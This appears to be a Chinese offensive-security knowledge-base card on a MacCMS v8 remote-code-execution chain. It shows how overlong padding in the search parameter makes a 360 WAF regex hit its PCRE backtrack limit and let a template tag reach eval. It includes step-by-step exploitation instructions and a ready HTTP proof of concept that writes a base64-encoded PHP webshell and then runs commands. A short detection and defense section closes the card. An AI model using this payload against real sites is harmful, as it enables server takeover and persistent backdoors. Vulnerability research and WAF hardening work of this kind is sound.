---
id: web-generic-ssti-maccms-wd-backtrack-waf-ifex-eval
title: MacCMS v8 搜索 wd：超长 union(...) 触发 PCRE 回溯上限让 360 WAF 正则失配，{if-...} 标签进入 ifex eval 写马
type: scenario
domain: web
path: web/generic/ssti
technique: maccms-wd-pcre-backtrack-waf-bypass-ifex-eval
tags:
- web
- php
- maccms
- ssti
- pcre
- backtracking
- waf-bypass
- eval
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1227
  verified_at: '2026-12-14T07:18:55+08:00'
  notes: 已对照原文全文与14张图片核对；图06/07确认backtrack_limit默认100000及PHP 5.3.7起提高到1000000，图10确认未填充时被360拦截页拦截，图11为PHP 5.6.40下1000w填充绕过并执行phpinfo，图13为PHP 7.0.33下mysql_connect未定义Fatal error，图14为vod.php模板加载代码；已修正成功复现环境图的编号为图11；payload与WAF正则、ifex eval链一致，未在本机复跑
url: /docs/web/generic/ssti/web-generic-ssti-maccms-wd-backtrack-waf-ifex-eval/
draft: false
kb_aliases:
- MacCMS 80w 字符 RCE
- 360 chkSql 回溯绕过
- UNION([\s\S]*?)SELECT 回溯
- ifex eval 结合 WAF 绕过
- wd 参数 RCE
- 长填充绕过关键字黑名单
---

## 一句话结论

当 MacCMS v8 启用了 360 的 `chkSql` WAF 模块（正则含 `UNION([\s\S]*?)SELECT` 这类易回溯结构）时，在 `wd` 里提交超长 `union(aaaa…)` 填充，让 `preg_match` 的回溯次数超过 `pcre.backtrack_limit` 返回 `false`；WAF 用 `==1` 判断拦截，`false` 被当成"未命中"而放行。紧随填充之后的 `{if-A:…}{endif-A}` 标签即使含 `fputs`/`fopen`/`base64_` 等黑名单词也能原样进入模板 `$tpl->H`，被 `ifex()` 正则提取后在 `@eval` 中执行条件表达式，可用 `base64_decode` 拼出写 webshell 的语句。

## 原理

- **WAF 正则的回溯结构**：360 模块的 `StopAttack()` 用 `preg_match("/".$ArrFiltReq."/is",$value)==1` 判断；黑名单正则是一条巨大的交替，其中包含 `UNION([\s\S]*?)SELECT` 与 `UNION.+?SELECT(...)`。非贪婪的 `([\s\S]*?)`/`.+?` 在匹配 `UNION` 之后要寻找后面的 `SELECT`，找不到就逐字符回退重试。
- **超长填充耗尽回溯预算**：输入 `union(aaaa…){if-A:…}{endif-A}` 中 `UNION` 后没有 `SELECT`，引擎会在几十万到上千万个 `a` 上反复回溯，超过 `pcre.backtrack_limit` 后 PCRE 放弃，`preg_match` 返回 `false`。该值原文手册表记为 100000，PHP 5.3.7 起默认提高到 1000000（PHP bug #40846 的修复说明）；`false == 1` 为假，`StopAttack` 不调用 `chkShow()`，请求放行。
- **为什么黑名单词也能带过去**：正则交替按书写顺序尝试，`UNION…SELECT` 分支排在 `fputs`/`fopen`/`base64_`/`php`/`eval` 等关键字分支之前；回溯预算在 UNION 分支上就已耗尽，后面的关键字分支根本没机会匹配。于是 payload 里可以直白出现被禁函数名。
- **进入模板并 eval**：`chkSql()` 只做 `htmlspecialchars(urldecode(trim()))`，不拦 `{ } ( ) $ [ ]`；`wd` 经 `$tpl->P["wd"]` 被 `str_replace` 拼进 `$tpl->H`（搜索模板），随后 `$tpl->ifex()` 要求模板含 `{if-`，用 `{if-([\s\S]*?):([\s\S]+?)}([\s\S]*?){endif-\1}` 提取标志/条件/分支，并经 `asp2phpif()` 字符串替换后进入 `@eval("if($strif){…}")`——条件即任意 PHP 表达式。
- **写马 payload**：`print(fputs(fopen(base64_decode("Yy5waHA"),"w"),base64_decode("PD9waHAgQGV2YWwoJF9QT1NUW2NdKTsgPz4x")))` 会写出 `c.php`，内容为 `<?php @eval($_POST[c]); ?>1`；函数名用 base64 隐藏只是习惯，本链中即使明文也能过 WAF。
- **环境限制**：只有非默认模板会走到该 eval 分支（默认模板在搜索流程中提前退出）；原文环境 80w 字符不够、800w 也不够，最终用 1000w 才稳定触发；PHP 7.0 环境因代码使用 `mysql_connect` 等 PHP 7 已移除函数，在到达漏洞点前就 Fatal error（原文图 13），实际成功复现环境为 PHP 5.6.40（图 11）。

## 触发条件

- MacCMS v8 前台搜索入口 `index.php?m=vod-search` 可访问，`wd` 进入模板并被 `ifex()` 处理（使用非默认模板）。
- 启用了 360 的 `chkSql`/`StopAttack` WAF 模块，黑名单正则含易回溯的 UNION/SELECT 结构，且返回值只做 `==1` 布尔判断。
- `pcre.backtrack_limit` 为默认或较小值，请求体大小允许几十万到上千万字符（POST 比 GET 更现实）。
- 服务端 PHP 版本/配置不阻止超长 POST 与 `preg_match` 的 false 返回（本链依赖 PHP 5.x；PHP 7 下该 CMS 的 `mysql_connect` 等函数缺失会先 Fatal error）。

## 利用步骤

1. 确认目标使用 MacCMS v8、非默认模板，且搜索 `wd` 会被渲染（请求正常搜索词观察回显）。
2. 用普通 `{if-A:phpinfo()}{endif-A}` 测试是否被 WAF 拦截（360 拦截页/关键字命中）。
3. 构造 `wd = union(<N 个 a>){if-A:<写马表达式>}{endif-A}`；N 从 80 万起，按环境递增（原文最终 1000 万）。
4. POST 提交（`Content-Length` 相应增大）；若不再出现拦截页且模板正常渲染，说明 WAF 正则已因回溯超限返回 false。
5. 用 `{if-A:print(fputs(fopen(base64_decode(...),w),base64_decode(...)))}{endif-A}` 写 webshell，访问生成的 `c.php`，POST `c=...` 执行命令。
6. 若仍被拦，检查是否有其它 WAF 层、`pcre.jit`/`backtrack_limit` 配置、模板缓存与默认模板提前退出问题。

## PoC

```http
POST /index.php?m=vod-search HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: <约 1000 万 + payload 长度>

wd=union(aaaa…<约 1000 万个 a>…){if-A:print(fputs(fopen(base64_decode(Yy5waHA),w),base64_decode(PD9waHAgQGV2YWwoJF9QT1NUW2NdKTsgPz4x)))}{endif-A}
```

```text
base64_decode("Yy5waHA")                                  = "c.php"
base64_decode("PD9waHAgQGV2YWwoJF9QT1NUW2NdKTsgPz4x")      = "<?php @eval($_POST[c]); ?>1"
结果：模板渲染时 eval 执行 if(print(fputs(fopen("c.php","w"),"<?php @eval($_POST[c]); ?>1")))，
      在站点目录写出 c.php；随后 POST c=system('id'); 执行命令。
```

## 变体与关联

- **同原语不同 sink**：`[[web-php-rce-pcre-backtrack-limit-false-filter-bypass]]`（PCRE 回溯超限使 preg_match 返回 false 的一般手法与上传/WAF 场景）。
- **同 sink 不同过滤**：`[[web-generic-ssti-maccms-ifex-template-tag-eval-injection]]`（MacCMS ifex eval 注入本体，其边界写明"WAF 拦截 {if-} 时失效"，本卡即该边界的突破方式）。
- **同 CMS 其他 chkSql 绕过**：`[[web-generic-sqli-applecms-wd-double-encode-chksql-bypass]]`（双重编码绕过 chkSql）。
- **变体**：把填充放在 `UNION` 与 `SELECT` 之间（`UNION/*aaaa*/SELECT`）可针对 SQL 关键字黑名单；其它 CMS 只要 WAF 正则含 `.*`/`.+?` 且返回值做 `==1` 判断，都可尝试同一超长填充思路。
- **边界**：WAF 显式判断 `preg_match(...) === false` 并按拒绝处理、限制请求体大小、对 `{`/`}` 做实体化、默认模板提前退出、或模板缓存使注入不参与本次渲染时，该链失效。

## 检测与防御

- 防御：WAF 判断必须区分 `preg_match` 的 `1`/`0`/`false`，超限/出错按拒绝处理（fail-closed）；设置合理的请求体上限；对 `{if-`/`{endif-` 与 PHP 函数名组合告警。
- 应用侧：模板条件改为受限表达式解析，禁止 `eval` 求值用户可控内容；`wd` 进入模板前转义 `{`/`}` 或改用变量绑定；默认模板与自定义模板统一走安全渲染路径。
- 检测：超大 POST 体（几十万字符以上）且内容以 `union(`/填充字符开头、末尾跟 `{if-`；响应中无 WAF 拦截页但模板内容出现异常；站点目录新增 `c.php` 一类小体积 PHP 文件。
- 加固：升级 MacCMS 修复版本；`disable_functions` 对 `eval` 无效（语言结构），需从模板引擎层根治；限制 PHP 进程对站点目录的写权限。
